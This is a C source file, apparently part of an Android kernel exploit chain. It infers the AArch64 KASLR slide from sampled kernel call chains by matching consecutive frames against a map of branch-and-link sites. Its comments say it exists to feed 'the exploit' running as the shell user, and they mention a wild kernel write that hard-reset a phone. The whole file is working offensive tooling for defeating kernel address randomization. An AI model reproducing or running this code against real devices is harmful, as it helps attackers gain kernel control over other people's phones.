/*
 * slide - recover the KASLR slide from perfleak callchains, on the phone.
 *
 * The slide is the only thing the exploit cannot derive by itself on this
 * device: /proc/iomem is root-only and kallsyms is masked, so uid 2000 has to
 * infer _text from sampled kernel IPs.  perfleak (CHAINS=1) gives call chains;
 * every AArch64 `bl` encodes its target as pc + imm26*4, so a *consecutive pair*
 * of frames (inner = call target, outer = call site + 4) is a fingerprint of
 * the true slide.  Score all 512 candidates at 4 KB granularity and pick the
 * winner by how many bl sites line up.
 *
 * Usage:  slide chains.txt blmap.bin [textlen]
 *
 * Output is one machine-readable line at the end:
 *     SLIDE 0x168000 score=2068 margin=6.5
 * or
 *     SLIDE ambiguous ...
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define LB 0xffffff8008080000UL          /* _text at slide 0 */
#define SLIDE_MAX 0x200000UL             /* bootloader picks < 2 MB */
#define STEP 0x1000UL
#define WIN 0x200UL                      /* call return can sit inside the fn */
/*
 * A *noise* answer scores about npairs/16: a wrong slide still lands some
 * call-site offsets on a `bl` by chance, and the runner-up on every good boot
 * scored 317..379 out of ~3300 pairs.  The true slide scores ~54% of pairs.
 * An absolute floor of 200 therefore sat *below* the noise level, which is how
 * a wrong slide could be declared usable - and a wrong slide is not a miss, it
 * is a wild kernel write (the phone hard-reset on 2026-12-09 that way).
 * Require a fraction of the observed pairs instead.
 */
#define MIN_SCORE_FRAC_PCT 30
#define MIN_SCORE_ABS 600
#define MIN_MARGIN 3.0

static uint32_t *g_site, *g_tgt;
static uint32_t g_nsites, g_textlen = 0x1980000;

static int load_map(const char *path)
{
    FILE *f = fopen(path, "rb");
    unsigned char hdr[12];
    size_t n;

    if (!f) {
        perror(path);
        return -1;
    }
    if (fread(hdr, 1, sizeof hdr, f) != sizeof hdr || memcmp(hdr, "BLM1", 4)) {
        fprintf(stderr, "%s: not a blmap\n", path);
        fclose(f);
        return -1;
    }
    memcpy(&g_textlen, hdr + 4, 4);
    memcpy(&g_nsites, hdr + 8, 4);
    g_site = malloc((size_t)g_nsites * 4);
    g_tgt = malloc((size_t)g_nsites * 4);
    if (!g_site || !g_tgt) {
        fprintf(stderr, "out of memory for %u sites\n", g_nsites);
        return -1;
    }
    for (uint32_t i = 0; i < g_nsites; i++) {
        unsigned char rec[8];

        if (fread(rec, 1, 8, f) != 8) {
            fprintf(stderr, "%s: truncated at %u\n", path, i);
            fclose(f);
            return -1;
        }
        memcpy(&g_site[i], rec, 4);
        memcpy(&g_tgt[i], rec + 4, 4);
    }
    fclose(f);
    n = g_nsites;
    fprintf(stderr, "map: %zu bl sites, text 0x%x\n", n, g_textlen);
    return 0;
}

static int map_lookup(uint64_t off, uint32_t *tgt)
{
    uint32_t lo = 0, hi = g_nsites;

    while (lo < hi) {
        uint32_t mid = lo + (hi - lo) / 2;

        if (g_site[mid] < off)
            lo = mid + 1;
        else
            hi = mid;
    }
    if (lo < g_nsites && g_site[lo] == off) {
        *tgt = g_tgt[lo];
        return 1;
    }
    return 0;
}

/* --- chains ------------------------------------------------------------- */

static uint64_t *g_in, *g_out;
static size_t g_npairs;

struct pairbuf { uint64_t *in, *out; size_t n, cap; };
static struct pairbuf pb;

static void add_pair(uint64_t in, uint64_t out)
{
    if (pb.n == pb.cap) {
        pb.cap = pb.cap ? pb.cap * 2 : 4096;
        pb.in = realloc(pb.in, pb.cap * 8);
        pb.out = realloc(pb.out, pb.cap * 8);
        if (!pb.in || !pb.out) {
            fprintf(stderr, "out of memory for pairs\n");
            exit(1);
        }
    }
    pb.in[pb.n] = in;
    pb.out[pb.n] = out;
    pb.n++;
}

static int load_chains(const char *path)
{
    FILE *f = fopen(path, "r");
    char line[8192];
    int nchains = 0;

    if (!f) {
        perror(path);
        return -1;
    }
    while (fgets(line, sizeof line, f)) {
        char *p;
        uint64_t ips[64];
        int n = 0;

        if (strncmp(line, "CHAIN", 5))
            continue;
        /* "CHAIN pc=0x... nr=N: ip ip ip" - the list starts after the colon */
        p = strchr(line, ':');
        if (!p)
            continue;
        p++;
        while (*p && n < 64) {
            char *end;
            unsigned long long v;

            while (*p == ' ')
                p++;
            if (!*p || *p == '\n')
                break;
            v = strtoull(p, &end, 16);
            if (end == p)
                break;
            if (v >= 0xffffff8000000000ULL && v < 0xffffffc000000000ULL)
                ips[n++] = (uint64_t)v;
            p = end;
        }
        if (n < 2)
            continue;
        nchains++;
        for (int k = 0; k < n - 1; k++)
            add_pair(ips[k], ips[k + 1]);
    }
    fclose(f);
    g_in = pb.in;
    g_out = pb.out;
    g_npairs = pb.n;
    fprintf(stderr, "chains: %d, pairs: %zu\n", nchains, g_npairs);
    return nchains > 0 ? 0 : -1;
}

static int score(uint64_t S)
{
    int hit = 0;

    for (size_t i = 0; i < g_npairs; i++) {
        uint64_t o, g;
        uint32_t t;

        if (g_out[i] < S + LB + 4)
            continue;
        o = g_out[i] - S - LB - 4;
        if (o >= g_textlen)
            continue;
        if (!map_lookup((uint32_t)o, &t))
            continue;
        if (g_in[i] < S + LB + t)
            continue;
        g = g_in[i] - S - LB - t;
        if (g <= WIN)
            hit++;
    }
    return hit;
}

int main(int argc, char **argv)
{
    uint64_t best = 0, second = 0;
    int best_s = -1, second_s = -1;
    int ncand = 0;

    if (argc < 3) {
        fprintf(stderr, "usage: %s chains.txt blmap.bin\n", argv[0]);
        return 2;
    }
    if (load_map(argv[2]) != 0)
        return 1;
    if (load_chains(argv[1]) != 0)
        return 1;

    static int scores[SLIDE_MAX / STEP];
    static uint64_t cand[SLIDE_MAX / STEP];

    for (uint64_t S = 0; S < SLIDE_MAX; S += STEP) {
        int s = score(S);

        scores[ncand] = s;
        cand[ncand] = S;
        ncand++;
    }

    /* top two */
    for (int i = 0; i < ncand; i++) {
        if (scores[i] > best_s) {
            second_s = best_s;
            second = best;
            best_s = scores[i];
            best = cand[i];
        } else if (scores[i] > second_s) {
            second_s = scores[i];
            second = cand[i];
        }
    }

    /* print the top five for the record */
    for (int rank = 0; rank < 5; rank++) {
        int bi = -1;

        for (int i = 0; i < ncand; i++)
            if (scores[i] >= 0 && (bi < 0 || scores[i] > scores[bi]))
                bi = i;
        if (bi < 0)
            break;
        printf("rank %d: slide 0x%06llx score %d\n", rank,
               (unsigned long long)cand[bi], scores[bi]);
        scores[bi] = -1;
    }

    if (best_s < MIN_SCORE_ABS ||
        best_s < (int)(g_npairs * MIN_SCORE_FRAC_PCT / 100)) {
        printf("SLIDE too-weak best=0x%llx score=%d need=%d of %zu pairs\n",
               (unsigned long long)best, best_s,
               (int)(g_npairs * MIN_SCORE_FRAC_PCT / 100) > MIN_SCORE_ABS
                   ? (int)(g_npairs * MIN_SCORE_FRAC_PCT / 100)
                   : MIN_SCORE_ABS,
               g_npairs);
        return 3;
    }
    if (second_s > 0 && (double)best_s / (double)second_s < MIN_MARGIN) {
        printf("SLIDE ambiguous best=0x%llx score=%d second=0x%llx score=%d\n",
               (unsigned long long)best, best_s,
               (unsigned long long)second, second_s);
        return 4;
    }
    printf("SLIDE 0x%llx score=%d runner_up=0x%llx score=%d margin=%.1f\n",
           (unsigned long long)best, best_s,
           (unsigned long long)second, second_s,
           second_s > 0 ? (double)best_s / (double)second_s : 0.0);
    return 0;
}
